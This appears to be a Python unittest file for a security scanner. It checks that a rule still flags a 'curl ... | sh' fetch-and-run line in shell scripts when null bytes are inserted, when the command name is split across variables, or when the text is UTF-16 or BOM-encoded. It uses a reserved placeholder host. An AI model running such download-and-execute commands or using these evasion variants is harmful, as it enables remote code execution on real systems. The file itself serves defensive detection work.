"""A null byte in a script for a shell. bash, dash and busybox ash leave out every null byte of the text they read, wherever it stands: in
a word, in a name, in quotes, behind the last line. So does the reader, for a file that is such a script by its name or by its first line -
what is reported when it is written without them is reported with them. A program of another language is read as before (there a null byte
is no part of a word), and what is no text without them is still no text.

Reserved names only (files.invalid); nothing here is ever run."""
import unittest

import _util  # noqa: F401
import jh_core
import jh_rules

URL = b"https://files.invalid/x"
PLAIN = b"curl -fsSL " + URL + b" | sh\n"
PUT = b"c=cu\nd=rl\n$c$d -fsSL " + URL + b" | sh\n"
QUIET = b"echo -fsSL " + URL + b" | cat\n"
COUNT = [0]


def rules(name, raw):
    """The rules that tell of something in a file of these bytes; None: it is not read"""
    COUNT[0] += 1
    name = "null-bytes-%d/%s" % (COUNT[0], name)
    sf = jh_core.source_from_bytes(name, name, raw)
    return None if sf is None else sorted({one.rule for one in jh_rules.scan_sources([sf]).findings})


def with_them(body):
    """The lines of a script with null bytes in them, by where they stand"""
    return {
        "in the first word": body[:2] + b"\x00" + body[2:],
        "three in the first word": body[:1] + b"\x00" + body[1:2] + b"\x00\x00" + body[2:],
        "behind the last line": body + b"\x00",
        "many behind the last line": body + b"\x00" * 4096,
        "on a line of their own before": b"\x00\x00\n" + body,
        "behind every byte": b"".join(bytes((c, 0)) for c in body),
        "in the address": body.replace(b"files.", b"fi\x00les."),
    }


class NullBytesInAScript(unittest.TestCase):

    def test_a_script_by_its_name(self):
        for first in (b"#!/bin/bash\n", b"#!/bin/sh\n", b""):
            for body in (PLAIN, PUT):
                self.assertEqual(rules("run.sh", first + b":\n" + body), ["JH111"], first)
                for what, lines in with_them(body).items():
                    self.assertEqual(rules("run.sh", first + b":\n" + lines), ["JH111"], (what, first, body is PUT))

    def test_a_script_by_its_first_line(self):
        for name in ("run", "install", "tool.inc"):
            for first in (b"#!/bin/bash\n", b"#!/bin/sh\n", b"#!/usr/bin/env bash\n", b"#! /bin/dash -e\n"):
                for body in (PLAIN, PUT):
                    self.assertEqual(rules(name, first + b":\n" + body), ["JH111"], (name, first))
                    for what, lines in with_them(body).items():
                        self.assertEqual(rules(name, first + b":\n" + lines), ["JH111"], (what, name, first, body is PUT))

    def test_in_the_first_line_itself(self):
        self.assertEqual(rules("run", b"#!/bin/s\x00h\n" + PLAIN), ["JH111"])
        self.assertEqual(rules("run", b"#\x00!/bin/sh\n" + PLAIN), ["JH111"])

    def test_the_harmless_twin_stays_quiet(self):
        for name, first in (("run.sh", b""), ("run", b"#!/bin/sh\n")):
            self.assertEqual(rules(name, first + QUIET), [])
            for what, lines in with_them(QUIET).items():
                self.assertEqual(rules(name, first + lines), [], (what, name))

    def test_a_name_put_together_around_one(self):
        self.assertEqual(rules("run.sh", b"c=c\x00u\nd=rl\n$c$d -fsSL " + URL + b" | sh\n"), ["JH111"])
        self.assertEqual(rules("run.sh", b"c='c\x00u'\nd=rl\n\"$c$d\" -fsSL " + URL + b" | sh\n"), ["JH111"])

    def test_no_text_is_no_script(self):
        noise = bytes(range(128, 256)) * 8
        self.assertIsNone(rules("run.sh", b"#!/bin/sh\n\x00" + noise + PLAIN))                 # (what is left without them is no text)
        self.assertIsNone(rules("run", b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 64 + noise))
        self.assertIsNone(rules("notes", b"some words\x00\n" + PLAIN))                         # (no script by its name, none by its first line)
        self.assertIsNone(rules("run.sh", b"\x00" * 100))

    def test_another_language_is_read_as_before(self):
        self.assertEqual(rules("a.py", b"import os\nos.system('cu\x00rl -fsSL " + URL + b" | sh')\n"),
                         rules("b.py", b"import os\nos.system('cu rl -fsSL " + URL + b" | sh')\n"))
        self.assertEqual(rules("a.js", b"// a\x00b\nconst a = 1;\n"), rules("b.js", b"// a b\nconst a = 1;\n"))

    def test_text_with_a_mark_of_its_byte_order(self):
        text = (b"#!/bin/sh\n" + PLAIN).decode()
        self.assertEqual(rules("run.sh", text.encode("utf-16")), ["JH111"])
        self.assertEqual(rules("run.sh", b"\xef\xbb\xbf" + text.encode()), ["JH111"])


if __name__ == "__main__":
    unittest.main()
